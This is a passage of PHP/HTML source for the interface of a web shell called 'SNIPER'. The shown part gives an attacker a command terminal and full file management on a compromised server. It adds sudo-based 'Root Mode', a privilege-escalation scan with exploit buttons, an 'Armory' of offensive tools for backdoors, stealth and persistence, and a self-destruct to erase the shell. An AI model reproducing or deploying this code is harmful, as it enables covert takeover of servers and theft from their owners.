        .pv-body { padding: 10px 14px; }
        .pv-item { display: flex; align-items: flex-start; gap: 10px; padding: 8px 10px; margin-bottom: 4px; background: var(--gray); border-radius: 6px; border-left: 3px solid transparent; font-size: .78rem; flex-wrap: wrap; }
        .pv-item.danger { border-left-color: var(--primary); }
        .pv-item.warn { border-left-color: var(--warning); }
        .pv-item.ok { border-left-color: var(--success); }
        .pv-item .pv-icon { flex-shrink: 0; margin-top: 2px; }
        .pv-item .pv-path { font-family: 'Courier New', monospace; color: var(--cyan); word-break: break-all; flex-grow: 1; min-width: 150px; }
        .pv-item .pv-info { font-size: .7rem; color: var(--muted); flex-grow: 1; min-width: 100%; }
        .pv-exploit-btn { background: rgba(255,0,51,.12) !important; border: 1px solid rgba(255,0,51,.35) !important; color: var(--primary) !important; padding: 3px 10px !important; font-size: .68rem !important; cursor: pointer; border-radius: 4px; white-space: nowrap; flex-shrink: 0; }
        .pv-exploit-btn:hover { background: rgba(255,0,51,.25) !important; }
        .pv-exploit-cmd { display: none; width: 100%; margin-top: 6px; padding: 10px 12px; background: #000; border: 1px solid rgba(255,0,51,.3); border-radius: 4px; font-family: 'Courier New', monospace; font-size: .74rem; color: var(--success); white-space: pre-wrap; word-break: break-all; position: relative; }
        .pv-cmd-label { font-size: .58rem; letter-spacing: 2px; color: var(--muted); margin-bottom: 5px; font-family: inherit; text-transform: uppercase; }
        .pv-cmd-text { color: var(--success); padding: 6px 8px; background: rgba(0,230,118,.05); border-left: 2px solid var(--success); margin-bottom: 8px; position: relative; padding-right: 60px; }
        .pv-exec-btn { background: rgba(0,230,118,.1) !important; border: 1px solid rgba(0,230,118,.4) !important; color: var(--success) !important; padding: 4px 14px !important; font-size: .68rem !important; cursor: pointer; border-radius: 4px; white-space: nowrap; font-family: inherit; transition: all .15s; }
        .pv-exec-btn:hover { background: rgba(0,230,118,.25) !important; box-shadow: 0 0 10px rgba(0,230,118,.2); }
        .pv-exec-btn:disabled { opacity: .4; cursor: wait; }
        .pv-result { margin-top: 8px; padding: 8px 10px; background: rgba(0,195,255,.04); border: 1px dashed rgba(0,195,255,.25); border-radius: 4px; color: var(--cyan); font-size: .7rem; white-space: pre-wrap; word-break: break-all; }
        .pv-copy-btn { position: absolute; top: 4px; right: 4px; background: transparent; border: 1px solid var(--border); color: var(--muted); font-size: .58rem; padding: 1px 7px; border-radius: 3px; cursor: pointer; }
        .pv-copy-btn:hover { color: var(--cyan); border-color: var(--cyan); }
        .pv-cron-content { display: none; width: 100%; margin-top: 6px; padding: 8px 12px; background: #000; border: 1px solid var(--border); border-radius: 4px; font-family: 'Courier New', monospace; font-size: .7rem; color: var(--muted); white-space: pre-wrap; max-height: 200px; overflow-y: auto; }
        .pv-copy-btn { position: absolute; top: 4px; right: 4px; background: var(--gray); border: 1px solid var(--border); color: var(--muted); padding: 2px 8px; font-size: .62rem; cursor: pointer; border-radius: 3px; }
        .pv-copy-btn:hover { color: var(--cyan); border-color: var(--cyan); }
        .pv-warning-box { padding: 10px 14px; background: rgba(255,0,51,.08); border: 1px solid rgba(255,0,51,.25); border-radius: 6px; color: var(--accent); font-size: .78rem; margin-bottom: 8px; }
        .pv-info-box { padding: 10px 14px; background: rgba(0,229,255,.04); border: 1px solid rgba(0,229,255,.15); border-radius: 6px; color: var(--cyan); font-size: .78rem; margin-bottom: 8px; font-family: 'Courier New', monospace; word-break: break-all; }
        .pv-empty { padding: 6px 10px; color: var(--muted); font-size: .75rem; font-style: italic; }
        .pv-toggle-btn { background: var(--gray) !important; border: 1px solid var(--border) !important; color: var(--cyan) !important; padding: 3px 10px !important; font-size: .68rem !important; cursor: pointer; border-radius: 4px; white-space: nowrap; flex-shrink: 0; }
        .pv-toggle-btn:hover { border-color: var(--cyan) !important; }

        /* ===== Terminal ===== */
        .terminal-wrap { margin-top: 16px; }
        .terminal-toolbar { display: flex; justify-content: space-between; align-items: center; padding: 8px 12px; background: #0d1420; border: 1px solid var(--border); border-bottom: none; border-radius: 8px 8px 0 0; }
        .terminal-toolbar .tt-title { font-size: .82rem; color: var(--muted); letter-spacing: 1px; }
        .terminal-toolbar .controls { gap: 6px; }
        .terminal-toolbar .btn-small { background: transparent; color: var(--text); font-family: inherit; }
        .terminal-pane { display: flex; flex-direction: column; background: #0a0e14; border: 1px solid var(--border); border-radius: 0 0 8px 8px; min-height: 380px; height: 46vh; font-family: 'Courier New', monospace; }
        #termScroll { flex: 1; overflow-y: auto; overflow-x: hidden; padding: 12px 0 4px; white-space: pre-wrap; word-break: break-word; color: #c9d1d9; font-size: .88rem; line-height: 1.45; }
        #termScroll::-webkit-scrollbar { width: 8px; }
        #termScroll::-webkit-scrollbar-thumb { background: #2a3444; border-radius: 4px; }
        #termBuffer { padding: 0 14px; }
        .term-line-cmd { color: #00ff99; font-weight: bold; }
        .term-out { color: #c9d1d9; margin-bottom: 2px; }
        .term-input-line { display: flex; align-items: flex-start; gap: 8px; padding: 4px 14px 14px 14px; flex-shrink: 0; }
        .term-prompt { color: #ff0033; font-weight: bold; white-space: nowrap; font-size: .88rem; line-height: 1.5; user-select: none; cursor: default; }
        #termCmd { flex: 1; min-height: 0; width: auto; height: auto; background: transparent; border: none; outline: none; resize: none; overflow-x: hidden; padding: 0; color: #ffffff; caret-color: #00ff99; font-family: 'Courier New', monospace; font-size: .88rem; line-height: 1.5; max-height: 160px; overflow-y: auto; white-space: pre-wrap; }
        #termCmd::placeholder { color: #55637a; }
        .terminal-pane.term-tall { height: 78vh; min-height: 500px; }
        .terminal-pane.term-max { position: fixed; inset: 16px; z-index: 9600; height: auto; min-height: 0; box-shadow: 0 0 70px rgba(255, 0, 51, .35); }
    </style>
</head>
<body>
    <canvas class="matrix-bg" id="matrixCanvas"></canvas>

    <!-- ===== Root Mode Modal ===== -->
    <div id="rootModal" class="modal-overlay">
        <div class="modal-box root-modal-box">
            <div class="modal-header">
                <div class="modal-title-group">
                    <i class="fas fa-user-shield"></i>
                    <div>
                        <div class="modal-file-name">Root Mode</div>
                        <div style="font-size:.72rem;color:var(--muted);margin-top:2px;">Elevated file operations via sudo</div>
                    </div>
                </div>
                <button type="button" class="btn-small close-modal" onclick="document.getElementById('rootModal').classList.remove('active')">&times;</button>
            </div>
            <div style="padding:18px 22px;">
                <div style="font-size:.8rem;color:var(--muted);margin-bottom:12px;">
                    Enter the sudo password to unlock root powers for browsing,
                    viewing, downloading and modifying protected files.
                    Auto-locks after 30 minutes of inactivity.
                </div>
                <input type="password" id="rootPw" placeholder="sudo password" autocomplete="off"
                       onkeydown="if(event.key==='Enter'){event.preventDefault();jsRootUnlock();}">
                <div style="display:flex;gap:10px;margin-top:14px;">
                    <button type="button" class="btn-small" onclick="jsRootUnlock()" style="border-color:var(--primary);color:var(--primary);">
                        <i class="fas fa-unlock"></i> Unlock
                    </button>
                    <?php if (rootModeOn()): ?>
                    <button type="button" class="btn-small" onclick="jsRootLock()">
                        <i class="fas fa-lock"></i> Lock Now
                    </button>
                    <?php endif; ?>
                </div>
            </div>
        </div>
    </div>

    <!-- ===== Root Mode submit form ===== -->
    <form method="post" id="rootForm" style="display:none;">
        <input type="hidden" name="root_op" id="rootOpF">
        <input type="hidden" name="root_password" id="rootPwF">
        <input type="hidden" name="work_dir" value="<?php echo htmlspecialchars($work_dir); ?>">
    </form>

    <!-- ===== File Viewer Modal ===== -->
    <div id="fileModal" class="modal-overlay">
        <div class="modal-box">
            <div class="modal-header">
                <div class="modal-title-group">
                    <i class="fas fa-file-code"></i>
                    <div>
                        <div class="modal-file-name" id="modalFileName">&mdash;</div>
                        <div style="font-size:0.72rem;color:var(--muted);margin-top:2px;" id="modalFilePath"></div>
                    </div>
                </div>
                <div class="modal-meta">
                    <span id="modalFileSize"></span>
                    <span>&middot;</span>
                    <span id="modalFilePerms"></span>
                </div>
                <div class="modal-actions">
                    <button type="button" class="btn-small" onclick="startEditFile()" id="btnEdit">
                        <i class="fas fa-pen"></i> Edit
                    </button>
                    <button type="button" class="btn-small" onclick="downloadCurrentFile()">
                        <i class="fas fa-download"></i> Download
                    </button>
                    <button type="button" class="btn-small" onclick="togglePermPanel()">
                        <i class="fas fa-lock"></i> Perms
                    </button>
                    <button type="button" class="btn-small" onclick="copyFileContent()">
                        <i class="fas fa-copy"></i> Copy
                    </button>
                    <button type="button" class="btn-small close-modal" onclick="closeFileModal()">
                        <i class="fas fa-times"></i> Close
                    </button>
                </div>
            </div>

            <div class="modal-fileops">
                <span class="mfo-label"><i class="fas fa-tools"></i> Ops:</span>
                <button type="button" class="btn-small" onclick="jsRename(fileData.path, fileData.name)"><i class="fas fa-pen"></i> Rename</button>
                <button type="button" class="btn-small" onclick="jsCopyMove('copy')"><i class="fas fa-clone"></i> Copy</button>
                <button type="button" class="btn-small" onclick="jsCopyMove('move')"><i class="fas fa-arrows-alt"></i> Move</button>
                <button type="button" class="btn-small" onclick="jsOp('zip', fileData.path)"><i class="fas fa-archive"></i> Zip</button>
                <button type="button" class="btn-small ia-danger-bg" onclick="jsDelete(fileData.path, false, true)"><i class="fas fa-trash"></i> Delete</button>
            </div>

            <div class="edit-toolbar" id="editToolbar" style="display:none;">
                <span><i class="fas fa-circle" style="font-size:0.5rem;color:var(--warning);"></i> EDIT MODE &mdash; editing <b id="editFileNameLabel"></b></span>
                <span style="color:var(--muted);">Ctrl+S to save</span>
            </div>

            <?php if ($save_status): ?>
            <div class="status-flash status-<?php echo $save_status; ?>">
                <i class="fas fa-<?php echo $save_status === 'success' ? 'check-circle' : 'exclamation-triangle'; ?>"></i>
                <?php echo htmlspecialchars($save_message); ?>
            </div>
            <?php endif; ?>
            <?php if ($chmod_status): ?>
            <div class="status-flash status-<?php echo $chmod_status; ?>">
                <i class="fas fa-<?php echo $chmod_status === 'success' ? 'check-circle' : 'exclamation-triangle'; ?>"></i>
                <?php echo htmlspecialchars($chmod_message); ?>
            </div>
            <?php endif; ?>

            <div class="perm-panel" id="permPanel" style="display:none;">
                <h4><i class="fas fa-shield-alt"></i> Permission Details</h4>
                <div class="perm-grid" id="permGrid"></div>
                <form method="post" class="perm-form" onsubmit="syncChmodPath(this)">
                    <input type="hidden" name="work_dir" value="<?php echo htmlspecialchars($work_dir); ?>">
                    <input type="hidden" name="chmod_path" id="chmodPathInput" value="">
                    <label for="chmodValue">Change to octal:</label>
                    <input type="text" name="chmod_value" id="chmodValue" placeholder="e.g. 644" maxlength="4" pattern="[0-7]{3,4}" required>
                    <button type="submit" name="chmod_action" value="1" class="btn-chmod"><i class="fas fa-key"></i> Apply chmod</button>
                </form>
            </div>

            <div class="modal-body">
                <div class="modal-img-wrap" id="modalImgWrap" style="display:none;">
                    <img id="modalImg" alt="preview">
                </div>
                <pre class="modal-content-area" id="modalContent">// No file loaded</pre>
                <form method="post" id="saveForm" class="edit-form" style="display:none;">
                    <input type="hidden" name="edit_path" id="editPathInput" value="">
                    <input type="hidden" name="work_dir" value="<?php echo htmlspecialchars($work_dir); ?>">
                    <textarea name="file_content" id="editTextarea" class="modal-content-area editing" spellcheck="false"></textarea>
                    <div class="edit-actions">
                        <button type="button" class="btn-cancel" onclick="cancelEdit()"><i class="fas fa-times"></i> Cancel</button>
                        <button type="submit" name="save_file_action" value="1" class="btn-save"><i class="fas fa-save"></i> Save to disk</button>
                    </div>
                </form>
            </div>
            <div class="modal-footer">
                <span><i class="fas fa-info-circle"></i> ESC close &middot; Edit saves directly to disk</span>
                <span id="modalLineCount"></span>
            </div>
        </div>
    </div>

    <form method="get" id="reopenForm" style="display:none;">
        <input type="hidden" name="work_dir" value="<?php echo htmlspecialchars($work_dir); ?>">
        <input type="hidden" name="view_file" id="reopenViewPath" value="">
    </form>
    <div class="container">
        <?php if ($flash): ?>
        <div class="flash-bar flash-<?php echo $flash['type']; ?>">
            <i class="fas fa-<?php echo $flash['type'] === 'success' ? 'check-circle' : 'exclamation-triangle'; ?>"></i>
            <?php echo htmlspecialchars($flash['message']); ?>
            <button type="button" onclick="this.parentElement.remove()">&times;</button>
        </div>
        <?php endif; ?>

        <form method="post" id="opsForm" style="display:none;">
            <input type="hidden" name="work_dir" value="<?php echo htmlspecialchars($work_dir); ?>">
            <input type="hidden" name="file_op" id="opsField_op">
            <input type="hidden" name="target" id="opsField_target">
            <input type="hidden" name="dest" id="opsField_dest">
        </form>

        <form method="post" id="batchForm" style="display:none;">
            <input type="hidden" name="work_dir" value="<?php echo htmlspecialchars($work_dir); ?>">
            <input type="hidden" name="file_op" id="bfOp">
            <input type="hidden" name="targets_json" id="bfJson">
        </form>

        <div class="selbar" id="selBar" style="display:none;">
            <i class="fas fa-check-double" style="color:var(--primary);"></i>
            <strong id="selCountN">0</strong>&nbsp;selected
            <button type="button" class="btn-small ia-danger-bg" onclick="batchDeleteSelected()"><i class="fas fa-trash"></i> Delete</button>
            <button type="button" class="btn-small" onclick="batchZipSelected()"><i class="fas fa-archive"></i> Zip &amp; Download</button>
            <button type="button" class="btn-small close-modal" onclick="clearSelection()">Clear</button>
        </div>

        <div class="top-bar">
            <button type="button" class="destruct-btn" onclick="jsSelfDestruct()" title="Delete this shell from the server"><i class="fas fa-skull"></i> Self Destruct</button>
            <a href="?logout=1" class="logout-btn"><i class="fas fa-sign-out-alt"></i> Logout</a>
        </div>

        <header>
            <div class="logo"><span class="logo-ic"><i class="fas fa-crosshairs"></i></span>SNIPER</div>
            <div class="subtitle">Advanced Terminal Interface <span class="ver-chip"><?php echo SHELL_VER; ?></span><?php if (rootModeOn()): ?> <span class="root-chip"><i class="fas fa-user-shield"></i> ROOT MODE</span><?php endif; ?></div>
        </header>

        <div class="grid-container">
            <div class="card" id="explorerCard">
                <h2 class="card-title"><i class="fas fa-folder-open"></i> File Explorer</h2>

                <div class="path-container">
                    <strong style="color:var(--muted);font-size:0.9rem;">Path</strong>
                    <div class="current-path"><?php echo htmlspecialchars($work_dir); ?></div>
                </div>

                <div class="path-container">
                    <div class="breadcrumb">
                        <?php
                        $path_parts = explode('/', trim($work_dir, '/'));
                        $path_accum = '';
                        echo '<a href="#" onclick="changeDir(\'/\')">Root</a>';
                        foreach ($path_parts as $part) {
                            if ($part === '') continue;
                            $path_accum .= '/' . $part;
                            echo '<span style="color:#444">/</span><a href="#" onclick="changeDir(\'' . htmlspecialchars($path_accum, ENT_QUOTES) . '\')">' . htmlspecialchars($part) . '</a>';
                        }
                        ?>
                    </div>
                </div>

                <div class="directory-select">
                    <select id="dirSelect">
                        <?php
                        $dirs = array_filter(glob('*') ?: [], 'is_dir');
                        array_unshift($dirs, '.');
                        if ($work_dir !== '/') array_unshift($dirs, '..');
                        foreach ($dirs as $dir) {
                            $selected = ($dir === '.') ? 'selected' : '';
                            $dir_path = ($dir === '.') ? $work_dir : (($dir === '..') ? dirname($work_dir) : $work_dir . '/' . $dir);
                            echo '<option value="' . htmlspecialchars($dir_path) . '" ' . $selected . '>' . htmlspecialchars($dir) . '</option>';
                        }
                        ?>
                    </select>
                    <button type="button" onclick="handleDirChange()"><i class="fas fa-sync-alt"></i> Go</button>
                </div>

                <div class="fm-toolbar">
                    <form method="post" enctype="multipart/form-data" class="fm-upload" id="uploadForm">
                        <input type="hidden" name="up_work_dir" value="<?php echo htmlspecialchars($work_dir); ?>">
                        <label class="fm-btn" for="upload_input"><i class="fas fa-cloud-upload-alt"></i> Upload</label>
                        <input type="file" name="upload_input[]" id="upload_input" multiple style="display:none;" onchange="document.getElementById('uploadForm').submit()">
                    </form>
                    <button type="button" class="fm-btn" onclick="jsNew('newfile')"><i class="fas fa-file-medical"></i> New File</button>
                    <button type="button" class="fm-btn" onclick="jsNew('newfolder')"><i class="fas fa-folder-plus"></i> New Folder</button>
                    <button type="button" class="fm-btn <?php echo rootModeOn() ? 'fm-btn-root' : ''; ?>" id="rootBtn" onclick="jsRootClick()" title="Elevated operations via sudo">
                        <i class="fas fa-user-shield"></i> <span id="rootLbl"><?php echo rootModeOn() ? 'ROOT ON' : 'Root Mode'; ?></span>
                    </button>
                    <span style="flex:1;"></span>
                    <?php
                    $qbase = function(array $over) use ($work_dir, $sort_by, $sort_dir, $show_hidden) {
                        return '?' . http_build_query(array_merge([
                            'work_dir' => $work_dir,
                            'sort' => $sort_by,
                            'dir' => $sort_dir === SORT_ASC ? 'asc' : 'desc',
                            'show_hidden' => $show_hidden ? '1' : '0',
                            'page' => 1,
                        ], $over));
                    };
                    ?>
                    <a class="fm-btn" href="<?php echo $qbase(['show_hidden' => $show_hidden ? '0' : '1']); ?>" title="Toggle hidden files">
                        <i class="fas fa-<?php echo $show_hidden ? 'eye-slash' : 'eye'; ?>"></i> Hidden
                    </a>
                    <button type="button" class="fm-btn" id="viewToggle" onclick="jsToggleView()"><i class="fas fa-list"></i> View</button>
                    <button type="button" class="fm-btn" onclick="jsDupes()"><i class="fas fa-clone"></i> Duplicates</button>
                    <button type="button" class="fm-btn" onclick="jsPrivesc()"><i class="fas fa-bolt"></i> Privesc</button>
                    <button type="button" class="fm-btn" onclick="jsArmory()" title="Offensive toolkit — 23 tools"><i class="fas fa-bomb"></i> Armory</button>
                    <label class="fm-btn" title="Select all on this page"><input type="checkbox" id="selectAllChk" style="accent-color:#ff0033;"> All</label>
                    <button type="button" class="fm-btn" onclick="jsFs()" title="Fullscreen"><i class="fas fa-expand"></i></button>
                </div>

                <div class="fm-controls">
                    <div class="search-wrap">
                        <i class="fas fa-search"></i>
                        <input type="text" id="searchBox" placeholder="Filter by name..." autocomplete="off">
                    </div>
                    <span class="ctl-label">Sort:</span>
                    <a class="sort-btn <?php echo $sort_by==='name'?'sort-active':''; ?>" href="<?php echo $qbase(['sort'=>'name','dir'=>$sort_by==='name'?($sort_dir===SORT_ASC?'desc':'asc'):'asc']); ?>">
                        Name <?php if($sort_by==='name') echo $sort_dir===SORT_ASC?'▲':'▼'; ?>
                    </a>
                    <a class="sort-btn <?php echo $sort_by==='size'?'sort-active':''; ?>" href="<?php echo $qbase(['sort'=>'size','dir'=>$sort_by==='size'?($sort_dir===SORT_ASC?'desc':'asc'):'asc']); ?>">
                        Size <?php if($sort_by==='size') echo $sort_dir===SORT_ASC?'▲':'▼'; ?>
                    </a>
                    <a class="sort-btn <?php echo $sort_by==='date'?'sort-active':''; ?>" href="<?php echo $qbase(['sort'=>'date','dir'=>$sort_by==='date'?($sort_dir===SORT_ASC?'desc':'asc'):'asc']); ?>">
                        Date <?php if($sort_by==='date') echo $sort_dir===SORT_ASC?'▲':'▼'; ?>
                    </a>
                    <span style="flex:1;"></span>
                    <span class="item-count" id="itemCount"><?php echo $scan_denied ? '⚠ permission denied' : (count($directories) . ' dirs · ' . $total_files . ' files'); ?></span>
                </div>

                <!-- Duplicate finder results -->
                <div id="dupesPanel" class="dupes-panel" style="display:none;">
                    <div class="dp-head">
                        <strong><i class="fas fa-clone"></i> Duplicate Files (name+size match)</strong>
                        <button type="button" class="btn-small close-modal" onclick="document.getElementById('dupesPanel').style.display='none'">&times;</button>
                    </div>
                    <div id="dupeResults" class="dp-body">Scanning...</div>
                </div>

                <!-- Privesc scan results -->
                <div id="privescPanel" style="display:none;margin-top:12px;">
                    <div style="display:flex;justify-content:space-between;align-items:center;padding:10px 14px;border-bottom:1px solid var(--border);background:rgba(255,171,0,.06);border-radius:8px 8px 0 0;">
                        <strong style="color:var(--warning);font-size:.85rem;"><i class="fas fa-bolt"></i> PRIVILEGE ESCALATION SCAN</strong>
                        <button type="button" style="background:transparent;border:1px solid var(--border);color:var(--muted);padding:4px 10px;border-radius:4px;cursor:pointer;font-size:.8rem;" onclick="document.getElementById('privescPanel').style.display='none'">&times;</button>
                    </div>
                    <div style="padding:8px 14px;background:rgba(0,230,118,.08);border-bottom:1px solid rgba(0,230,118,.25);font-size:.72rem;color:var(--success);">
                        <i class="fas fa-lock"></i> READ-ONLY SCAN — Nothing modified or deleted during scanning. Exploits ask permission first, then run only on your confirmation.
                    </div>
                    <div id="privescResults" style="max-height:650px;overflow-y:auto;padding:14px;background:#0b0b0b;border:1px solid var(--border);border-top:none;border-radius:0 0 8px 8px;font-size:.82rem;"></div>
                </div>

                                <!-- ARMORY offensive toolkit -->
                <div id="armoryModal" class="modal-overlay" style="display:none;">
                    <div class="arm-panel">
                        <div class="arm-head">
                            <div class="arm-title"><i class="fas fa-bomb"></i> ARMORY <span class="arm-ver">27 TOOLS · OFFENSIVE</span></div>
                            <button type="button" class="arm-close" onclick="jsArmoryClose()"><i class="fas fa-times"></i></button>
                        </div>
                        <div class="arm-body">
                            <div class="arm-sidebar">
                                <button type="button" class="arm-cat arm-cat-active" data-cat="recon" onclick="armRenderCat('recon')"><i class="fas fa-satellite-dish"></i> RECON</button>
                                <button type="button" class="arm-cat" data-cat="exploit" onclick="armRenderCat('exploit')"><i class="fas fa-crosshairs"></i> EXPLOITATION</button>
                                <button type="button" class="arm-cat" data-cat="backdoor" onclick="armRenderCat('backdoor')"><i class="fas fa-user-secret"></i> BACKDOOR</button>
                                <button type="button" class="arm-cat" data-cat="network" onclick="armRenderCat('network')"><i class="fas fa-network-wired"></i> NETWORK</button>
                                <button type="button" class="arm-cat" data-cat="stealth" onclick="armRenderCat('stealth')"><i class="fas fa-ghost"></i> STEALTH</button>
                                <button type="button" class="arm-cat" data-cat="persist" onclick="armRenderCat('persist')"><i class="fas fa-virus"></i> PERSISTENCE</button>
                            </div>
                            <div class="arm-main">
                                <div id="armToolsWrap">
                                    <div class="arm-grid" id="armToolGrid"></div>
                                </div>
                                <div id="armToolDetail" style="display:none;">
                                    <button type="button" class="arm-back-btn" onclick="armRenderCat(armCurCat)"><i class="fas fa-arrow-left"></i> Back to tools</button>
                                    <div class="arm-tool-title" id="armToolFormTitle"></div>
                                    <div class="arm-tool-desc" id="armToolDesc"></div>
                                    <div class="arm-form" id="armToolForm"></div>
                                    <div id="armConfirmBox" class="arm-confirm" style="display:none;">
                                        <div class="arm-confirm-title"><i class="fas fa-exclamation-triangle"></i> CONFIRMATION REQUIRED — REVIEW BEFORE EXECUTING</div>
                                        <div id="armConfirmDetails"></div>
                                        <button type="button" id="armConfirmGo" class="arm-confirm-go"><i class="fas fa-skull-crossbones"></i> CONFIRM &amp; EXECUTE</button>
                                    </div>
                                    <button type="button" id="armRunBtn" class="arm-run-btn" style="margin-top:4px;">RUN</button>
                                    <div class="arm-output" id="armOutput">// output will appear here</div>
                                </div>
                            </div>
                        </div>
                    </div>
                </div>
<div class="directory-grid" id="directoryGrid">
                    <?php foreach ($directories as $dir): ?>
                    <div class="directory-item folder <?php echo (empty($dir['readable']) && !rootModeOn()) ? 'locked' : ''; ?>" data-name="<?php echo htmlspecialchars(strtolower($dir['name'])); ?>">
                        <label class="selbox" onclick="event.stopPropagation()"><input type="checkbox" class="itemCheck" data-path="<?php echo htmlspecialchars($dir['path'], ENT_QUOTES); ?>"></label>
                        <div class="tile-click" onclick="changeDir('<?php echo htmlspecialchars($dir['path'], ENT_QUOTES); ?>')">
                            <i class="fas fa-folder tile-ic"></i>
                            <?php if (empty($dir['readable']) && !rootModeOn()): ?><i class="fas fa-lock lock-badge" title="No read permission"></i><?php endif; ?>
                            <div class="name"><?php echo htmlspecialchars($dir['name']); ?></div>
                        </div>
                        <div class="fmeta">
                            <span class="dsize" data-path="<?php echo htmlspecialchars($dir['path'], ENT_QUOTES); ?>">folder</span>
                            · <?php echo date('d M H:i', (int)$dir['mtime']); ?>
                            · <a href="#" class="dsz-link" data-ds="<?php echo htmlspecialchars($dir['path'], ENT_QUOTES); ?>" onclick="event.preventDefault();jsDirSize(this)">[size]</a>
                        </div>
                        <div class="lperms"><?php echo htmlspecialchars($dir['perms']); ?></div>
                        <div class="item-actions" onclick="event.stopPropagation()">
                            <i class="fas fa-pen ia-btn" title="Rename" onclick="jsRename('<?php echo htmlspecialchars($dir['path'], ENT_QUOTES); ?>','<?php echo htmlspecialchars($dir['name'], ENT_QUOTES); ?>')"></i>
                            <i class="fas fa-archive ia-btn" title="Zip" onclick="jsOp('zip','<?php echo htmlspecialchars($dir['path'], ENT_QUOTES); ?>')"></i>
                            <i class="fas fa-trash ia-btn ia-danger" title="Delete" onclick="jsDelete('<?php echo htmlspecialchars($dir['path'], ENT_QUOTES); ?>', true)"></i>
                        </div>
                    </div>
                    <?php endforeach; ?>
                    <?php foreach ($files_page as $file): ?>
                    <div class="directory-item file" data-name="<?php echo htmlspecialchars(strtolower($file['name'])); ?>">
                        <label class="selbox" onclick="event.stopPropagation()"><input type="checkbox" class="itemCheck" data-path="<?php echo htmlspecialchars($file['path'], ENT_QUOTES); ?>"></label>
                        <div class="tile-click" onclick="openFileViewer('<?php echo htmlspecialchars($file['path'], ENT_QUOTES); ?>')">
                            <?php if ($file['isimg']): ?>
                            <img class="thumb" loading="lazy" src="?raw_file=<?php echo urlencode($file['path']); ?>&t=<?php echo (int)$file['mtime']; ?>" alt="" onerror="this.style.display='none';this.nextElementSibling.style.display='block';">
                            <i class="fas fa-file-image tile-ic" style="display:none;"></i>
                            <?php else: ?>
                            <i class="fas <?php echo $file['iszip'] ? 'fa-file-archive' : 'fa-file'; ?> tile-ic"></i>
                            <?php endif; ?>
                            <div class="name"><?php echo htmlspecialchars($file['name']); ?></div>
                        </div>
                        <div class="fmeta"><?php echo formatBytes((int)$file['size']) . ' · ' . date('d M H:i', (int)$file['mtime']); ?></div>
                        <div class="lperms"><?php echo htmlspecialchars($file['perms']) . ($file['writable'] ? ' w' : ''); ?></div>
                        <div class="item-actions" onclick="event.stopPropagation()">
                            <i class="fas fa-download ia-btn" title="Download" onclick="jsDownload('<?php echo htmlspecialchars($file['path'], ENT_QUOTES); ?>')"></i>
                            <i class="fas fa-pen ia-btn" title="Rename" onclick="jsRename('<?php echo htmlspecialchars($file['path'], ENT_QUOTES); ?>','<?php echo htmlspecialchars($file['name'], ENT_QUOTES); ?>')"></i>
                            <?php if ($file['iszip']): ?>
                            <i class="fas fa-box-open ia-btn" title="Unzip here" onclick="jsOp('unzip','<?php echo htmlspecialchars($file['path'], ENT_QUOTES); ?>')"></i>
                            <?php endif; ?>
                            <i class="fas fa-trash ia-btn ia-danger" title="Delete" onclick="jsDelete('<?php echo htmlspecialchars($file['path'], ENT_QUOTES); ?>', false)"></i>
                        </div>
                    </div>
                    <?php endforeach; ?>
                </div>

                <?php if ($total_pages > 1): ?>
                <div class="pager">
                    <?php if ($page > 1): ?><a href="<?php echo $qbase(['page' => 1]); ?>">&laquo;</a><a href="<?php echo $qbase(['page' => $page - 1]); ?>">&lsaquo;</a><?php endif; ?>
                    <span class="pg-info">Page <?php echo $page; ?>/<?php echo $total_pages; ?> · <?php echo $total_files; ?> files</span>
                    <?php if ($page < $total_pages): ?><a href="<?php echo $qbase(['page' => $page + 1]); ?>">&rsaquo;</a><a href="<?php echo $qbase(['page' => $total_pages]); ?>">&raquo;</a><?php endif; ?>
                </div>
                <?php endif; ?>
            </div>
            <!-- Command Center -->
            <div class="card">
                <h2 class="card-title"><i class="fas fa-terminal"></i> Command Center</h2>

                <form id="commandForm" method="get">
                    <input type="hidden" name="work_dir" id="workDirInput" value="<?php echo htmlspecialchars($work_dir); ?>">
                    <input type="hidden" name="view_file" id="viewFileInput" value="">
                </form>

                <div class="terminal-wrap" id="terminalWrap">
                    <div class="terminal-toolbar">
                        <span class="tt-title"><i class="fas fa-terminal"></i> SNIPER TERMINAL</span>
                        <div class="controls">
                            <button type="button" class="btn-small" onclick="termFont(-1)" title="Smaller text">A-</button>
                            <button type="button" class="btn-small" onclick="termFont(1)" title="Bigger text">A+</button>
                            <button type="button" class="btn-small" id="termSizeBtn" onclick="termCycle()" title="Size: normal / tall / fullscreen (ESC = exit)"></button>
                            <button type="button" class="btn-small" onclick="termClear()" title="Clear screen"><i class="fas fa-trash-alt"></i></button>
                        </div>
                    </div>
                    <div id="terminalPane" class="terminal-pane">
                        <div id="termScroll">
                            <div id="termBuffer"></div>
                        </div>
                        <div class="term-input-line">
                            <span class="term-prompt" id="termPrompt">sniper:~$</span>
                            <textarea id="termCmd" rows="1" spellcheck="false"
                                placeholder="type a command… (Enter=run · Shift+Enter=new line · ↑/↓=history)"
                                autocomplete="off"></textarea>
                        </div>
                    </div>
                </div>
                <div id="termWelcome" style="display:none"><?php echo htmlspecialchars($output_content); ?></div>

                <div class="status-bar">
                    <div class="connection-indicator">
                        <div class="indicator"></div>
                        <span>Connected · <?php
                            $host = isset($_SERVER['HTTP_HOST']) ? $_SERVER['HTTP_HOST'] : 'localhost';
                            echo htmlspecialchars($host);
                        ?></span>
                    </div>
                    <div class="system-info">
                        <div class="info-item"><i class="fas fa-microchip"></i> PHP <?php echo $php_version; ?></div>
                        <div class="info-item"><i class="fas fa-server"></i> <?php echo htmlspecialchars($os_info); ?></div>
                        <div class="info-item"><i class="fas fa-clock"></i> <span id="clock"></span></div>
                    </div>
                </div>
            </div>

            <!-- System Overview -->
            <div class="card card-full">
                <h2 class="card-title"><i class="fas fa-chart-bar"></i> System Overview</h2>
                <div class="stat-grid">
                    <div class="stat-card">
                        <h3><i class="fas fa-server"></i> Hostname</h3>
                        <div class="stat-value sm-val"><?php echo htmlspecialchars($hostname_str); ?></div>
                        <div style="font-size:.8rem;color:var(--muted);margin-top:4px;">Server IP: <?php echo htmlspecialchars($server_ip); ?></div>
                    </div>
                    <div class="stat-card">
                        <h3><i class="fas fa-user-shield"></i> Client / Kernel</h3>
                        <div class="stat-value sm-val"><?php echo htmlspecialchars($client_ip); ?></div>
                        <div style="font-size:.78rem;color:var(--muted);margin-top:4px;"><?php echo htmlspecialchars($kernel_str); ?></div>
                    </div>
                    <div class="stat-card">
                        <h3><i class="fas fa-tasks"></i> Processes</h3>
                        <div class="stat-value"><?php echo $proc_count !== null ? $proc_count : '—'; ?></div>
